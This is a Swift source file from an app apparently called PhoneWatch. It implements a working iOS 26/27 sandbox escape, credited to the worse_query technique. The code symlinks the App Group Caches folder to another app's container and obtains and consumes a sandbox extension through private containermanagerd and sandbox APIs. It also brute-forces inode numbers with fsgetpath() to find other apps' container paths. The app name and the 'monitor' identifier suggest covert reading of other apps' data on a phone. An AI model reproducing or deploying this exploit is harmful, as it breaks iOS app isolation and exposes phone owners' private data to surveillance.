//
//  SandboxBridge.swift
//  PhoneWatch
//
//  worse_query-style sandbox bridge for iOS 26 and 27 (technique by forcequitOS and 0xjohnny,
//  github.com/forcequitOS/worse_query): swap the App Group's Library/Caches for a symlink to
//  another app's container, ask containermanagerd for a sandbox extension on that "part", and
//  consume the extension so this process can read the target for as long as the handle is held.
//

import Foundation
import Darwin

enum SandboxBridgeError: Int32, Error {
    case appGroupUnavailable = -1
    case symbolsUnavailable = -2
    case queryFailed = -3
    case symlinkFailed = -4
    case queryRejected = -5
    case extensionRefused = -6
    case targetMissing = -255

    var message: String {
        switch self {
        case .appGroupUnavailable:
            return "No App Group container. Sign PhoneWatch with a profile that includes App Groups (an enterprise profile, or AltStore/SideStore/Feather) to read other apps."
        case .symbolsUnavailable:
            return "The iOS container manager is not available on this version of iOS."
        case .queryFailed:
            return "Couldn't ask iOS for the container."
        case .symlinkFailed:
            return "Couldn't prepare the App Group container."
        case .queryRejected:
            return "iOS refused the container request."
        case .extensionRefused:
            return "iOS refused the sandbox extension."
        case .targetMissing:
            return "That app container doesn't exist."
        }
    }
}

enum SandboxBridge {
    static let appGroupIdentifier = "group.com.phonewatch.monitor"

    /// worse_query covers iOS 26.0 - 26.7.2 and iOS 27.x.
    static var isOperatingSystemSupported: Bool {
        let major = ProcessInfo.processInfo.operatingSystemVersion.majorVersion
        return major == 26 || major == 27
    }

    private static let queue = DispatchQueue(label: "app.phonewatch.sandbox.bridge")
    private static let symbols = WorseQuerySymbols()
    private static var didRecover = false

    static var isAvailable: Bool {
        isOperatingSystemSupported
            && symbols != nil
            && FileManager.default.containerURL(forSecurityApplicationGroupIdentifier: appGroupIdentifier) != nil
    }

    /// Restores the App Group's Library/Caches when a previous run stopped in the middle of a swap.
    static func prepare() {
        queue.sync {
            guard !didRecover else { return }
            didRecover = true
            restoreCachesDirectory()
        }
    }

    @discardableResult
    static func withAccess<T>(to path: String, _ body: (URL) throws -> T) throws -> T {
        try queue.sync {
            let handle = try makeExtension(for: path)
            defer {
                if handle >= 0 { symbols?.releaseExtension(handle) }
            }
            return try body(URL(fileURLWithPath: path))
        }
    }

    // MARK: - worse_query

    private static func makeExtension(for target: String) throws -> Int64 {
        guard isOperatingSystemSupported else { throw SandboxBridgeError.symbolsUnavailable }
        guard let symbols else { throw SandboxBridgeError.symbolsUnavailable }
        guard let groupURL = FileManager.default.containerURL(forSecurityApplicationGroupIdentifier: appGroupIdentifier) else {
            throw SandboxBridgeError.appGroupUnavailable
        }

        var info = stat()
        guard lstat(target, &info) == 0 else { throw SandboxBridgeError.targetMissing }

        let fm = FileManager.default
        let libraryURL = groupURL.appendingPathComponent("Library", isDirectory: true)
        let cachesURL = libraryURL.appendingPathComponent("Caches", isDirectory: true)
        try? fm.createDirectory(at: libraryURL, withIntermediateDirectories: true)
        try? fm.removeItem(at: cachesURL)
        do {
            try fm.createSymbolicLink(atPath: cachesURL.path, withDestinationPath: target)
        } catch {
            restoreCachesDirectory()
            throw SandboxBridgeError.symlinkFailed
        }
        defer { restoreCachesDirectory() }

        guard let query = symbols.queryCreate() else { throw SandboxBridgeError.queryFailed }
        defer { symbols.queryFree(query) }

        symbols.querySetClass(query, 7) // App Group container
        guard let identifier = symbols.xpcStringCreate(appGroupIdentifier) else { throw SandboxBridgeError.queryFailed }
        defer { symbols.xpcRelease(identifier) }
        symbols.querySetGroupIdentifiers(query, identifier)
        symbols.querySetPart(query, 3) // Library/Caches

        // App Group targets need a different flag bit on iOS 26.
        let isAppGroupTarget = target.hasPrefix("/private/var/mobile/Containers/Shared/AppGroup")
            || target.hasPrefix("/var/mobile/Containers/Shared/AppGroup")
        let altFlags = isAppGroupTarget && ProcessInfo.processInfo.operatingSystemVersion.majorVersion == 26
        symbols.querySetFlags(query, altFlags ? 0x0000000800000000 : 0x0000008000000000)

        guard let result = symbols.queryGetSingleResult(query) else { throw SandboxBridgeError.queryRejected }
        guard let token = symbols.copySandboxToken(result) else { throw SandboxBridgeError.extensionRefused }
        defer { free(token) }

        let handle = symbols.consumeExtension(token)
        guard handle >= 0 else { throw SandboxBridgeError.extensionRefused }
        return handle
    }

    private static func restoreCachesDirectory() {
        guard let groupURL = FileManager.default.containerURL(forSecurityApplicationGroupIdentifier: appGroupIdentifier) else { return }
        let fm = FileManager.default
        let libraryURL = groupURL.appendingPathComponent("Library", isDirectory: true)
        let cachesURL = libraryURL.appendingPathComponent("Caches", isDirectory: true)
        try? fm.createDirectory(at: libraryURL, withIntermediateDirectories: true)
        if (try? fm.destinationOfSymbolicLink(atPath: cachesURL.path)) != nil {
            try? fm.removeItem(at: cachesURL)
        }
        var isDir: ObjCBool = false
        if !fm.fileExists(atPath: cachesURL.path, isDirectory: &isDir) || !isDir.boolValue {
            try? fm.removeItem(at: cachesURL)
            try? fm.createDirectory(at: cachesURL, withIntermediateDirectories: true)
        }
    }
}

// MARK: - Private container manager symbols

private final class WorseQuerySymbols {
    typealias QueryCreateFn = @convention(c) () -> UnsafeMutableRawPointer?
    typealias QuerySetUInt64Fn = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    typealias QuerySetIdentifiersFn = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
    typealias QueryGetSingleResultFn = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    typealias QueryFreeFn = @convention(c) (UnsafeMutableRawPointer?) -> Void
    typealias CopySandboxTokenFn = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>?
    typealias SandboxConsumeFn = @convention(c) (UnsafePointer<CChar>?) -> Int64
    typealias SandboxReleaseFn = @convention(c) (Int64) -> Int32
    typealias XPCStringCreateFn = @convention(c) (UnsafePointer<CChar>?) -> UnsafeMutableRawPointer?
    typealias XPCReleaseFn = @convention(c) (UnsafeMutableRawPointer?) -> Void

    let queryCreate: QueryCreateFn
    let querySetClass: QuerySetUInt64Fn
    let querySetGroupIdentifiers: QuerySetIdentifiersFn
    let querySetFlags: QuerySetUInt64Fn
    let querySetPart: QuerySetUInt64Fn
    let queryGetSingleResult: QueryGetSingleResultFn
    let queryFree: QueryFreeFn
    let copySandboxToken: CopySandboxTokenFn
    let consumeExtension: SandboxConsumeFn
    let releaseExtension: SandboxReleaseFn
    let xpcStringCreate: XPCStringCreateFn
    let xpcRelease: XPCReleaseFn

    init?() {
        guard let manager = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL) else { return nil }
        func fromManager(_ name: String) -> UnsafeMutableRawPointer? {
            dlsym(manager, name)
        }
        guard let pCreate = fromManager("container_query_create"),
              let pSetClass = fromManager("container_query_set_class"),
              let pSetGroups = fromManager("container_query_set_group_identifiers"),
              let pSetFlags = fromManager("container_query_operation_set_flags"),
              let pSetPart = fromManager("container_query_operation_set_part"),
              let pGetResult = fromManager("container_query_get_single_result"),
              let pFree = fromManager("container_query_free"),
              let pCopyToken = fromManager("container_copy_sandbox_token") else { return nil }

        let xpcHandle = dlopen("/usr/lib/system/libxpc.dylib", RTLD_NOW | RTLD_LOCAL)
        let mainHandle = dlopen(nil, RTLD_NOW)
        let defaultHandle = UnsafeMutableRawPointer(bitPattern: -2) // RTLD_DEFAULT
        func globalSymbol(_ name: String, preferring extra: UnsafeMutableRawPointer? = nil) -> UnsafeMutableRawPointer? {
            for handle in [extra, defaultHandle, mainHandle, xpcHandle] {
                if let handle, let symbol = dlsym(handle, name) { return symbol }
            }
            return nil
        }
        guard let pConsume = globalSymbol("sandbox_extension_consume"),
              let pRelease = globalSymbol("sandbox_extension_release"),
              let pXPCString = globalSymbol("xpc_string_create", preferring: xpcHandle),
              let pXPCRelease = globalSymbol("xpc_release", preferring: xpcHandle) else { return nil }

        queryCreate = unsafeBitCast(pCreate, to: QueryCreateFn.self)
        querySetClass = unsafeBitCast(pSetClass, to: QuerySetUInt64Fn.self)
        querySetGroupIdentifiers = unsafeBitCast(pSetGroups, to: QuerySetIdentifiersFn.self)
        querySetFlags = unsafeBitCast(pSetFlags, to: QuerySetUInt64Fn.self)
        querySetPart = unsafeBitCast(pSetPart, to: QuerySetUInt64Fn.self)
        queryGetSingleResult = unsafeBitCast(pGetResult, to: QueryGetSingleResultFn.self)
        queryFree = unsafeBitCast(pFree, to: QueryFreeFn.self)
        copySandboxToken = unsafeBitCast(pCopyToken, to: CopySandboxTokenFn.self)
        consumeExtension = unsafeBitCast(pConsume, to: SandboxConsumeFn.self)
        releaseExtension = unsafeBitCast(pRelease, to: SandboxReleaseFn.self)
        xpcStringCreate = unsafeBitCast(pXPCString, to: XPCStringCreateFn.self)
        xpcRelease = unsafeBitCast(pXPCRelease, to: XPCReleaseFn.self)
    }
}

// MARK: - Container enumeration (pathleak)

/// Finds child directories under a path by brute-forcing inode numbers with fsgetpath(), the same
/// path enumeration the worse_query proof of concept uses. Container names are UUIDs, so this is
/// far cheaper than guessing them.
enum PathLeak {
    private typealias FSGetPathFn = @convention(c) (UnsafeMutablePointer<CChar>?, Int, UnsafeMutableRawPointer?, UInt64) -> Int
    private typealias StatFSFn = @convention(c) (UnsafePointer<CChar>?, UnsafeMutableRawPointer?) -> Int32

    private static let defaultHandle = UnsafeMutableRawPointer(bitPattern: -2)
    private static let kernelHandle = dlopen("/usr/lib/system/libsystem_kernel.dylib", RTLD_NOW | RTLD_LOCAL)
    private static let mainHandle = dlopen(nil, RTLD_NOW)

    private static func resolve(_ name: String) -> UnsafeMutableRawPointer? {
        for handle in [defaultHandle, mainHandle, kernelHandle] {
            if let handle, let symbol = dlsym(handle, name) { return symbol }
        }
        return nil
    }

    static func childPaths(of directory: String) -> [String] {
        childPaths(of: [directory])[directory] ?? []
    }

    /// Finds direct children of several directories in a single inode pass.
    static func childPaths(of directories: [String]) -> [String: [String]] {
        guard let fsGetPathPtr = resolve("fsgetpath"), let statFSPtr = resolve("statfs") else { return [:] }
        let fsGetPath = unsafeBitCast(fsGetPathPtr, to: FSGetPathFn.self)
        let statFS = unsafeBitCast(statFSPtr, to: StatFSFn.self)

        var dirs: [String] = []
        for raw in directories {
            var dir = raw
            while dir.count > 1 && dir.hasSuffix("/") {
                dir.removeLast()
            }
            if !dir.isEmpty && !dirs.contains(dir) { dirs.append(dir) }
        }
        guard !dirs.isEmpty else { return [:] }

        // Containers all live on the data volume, the same one as this app's own sandbox.
        // statfs() on a parent may be denied by the sandbox, so prefer our own container.
        var info = statfs()
        var rc = NSHomeDirectory().withCString { path in
            withUnsafeMutablePointer(to: &info) { statFS(path, UnsafeMutableRawPointer($0)) }
        }
        if rc != 0, let first = dirs.first {
            rc = first.withCString { path in
                withUnsafeMutablePointer(to: &info) { statFS(path, UnsafeMutableRawPointer($0)) }
            }
        }
        guard rc == 0 else { return [:] }

        var prefixPairs: [(dir: String, prefix: String)] = []
        for dir in dirs {
            let variants: [String] = dir.hasPrefix("/private")
                ? [dir, String(dir.dropFirst("/private".count))]
                : [dir, "/private" + dir]
            for prefix in variants { prefixPairs.append((dir, prefix)) }
        }

        var maxInode = baselineInode()
        maxInode = min(max(maxInode, 200_000), 4_000_000)

        var fsid = info.f_fsid
        var buffer = [CChar](repeating: 0, count: Int(PATH_MAX))
        var results: [String: [String]] = [:]

        withUnsafeMutablePointer(to: &fsid) { fsidPtr in
            let rawFSID = UnsafeMutableRawPointer(fsidPtr)
            for inode in UInt64(1)...maxInode {
                let length = fsGetPath(&buffer, buffer.count, rawFSID, inode)
                guard length > 0 else { continue }
                let path = String(cString: buffer)
                for pair in prefixPairs where path.hasPrefix(pair.prefix + "/") {
                    let rest = path.dropFirst(pair.prefix.count + 1)
                    if rest.isEmpty || rest.contains("/") { continue }
                    let normalized = pair.dir + "/" + rest
                    if !(results[pair.dir]?.contains(normalized) ?? false) {
                        results[pair.dir, default: []].append(normalized)
                    }
                    break
                }
            }
        }
        return results
    }

    /// A freshly created file's inode is a good upper bound for the inodes in use on the volume.
    private static func baselineInode() -> UInt64 {
        let fm = FileManager.default
        let url = fm.temporaryDirectory.appendingPathComponent("phonewatch-inode-\(UUID().uuidString)")
        var inode: UInt64 = 0
        if (try? Data("phonewatch".utf8).write(to: url)) != nil {
            var info = stat()
            if lstat(url.path, &info) == 0 {
                inode = UInt64(info.st_ino)
            }
            try? fm.removeItem(at: url)
        }
        return inode
    }
}
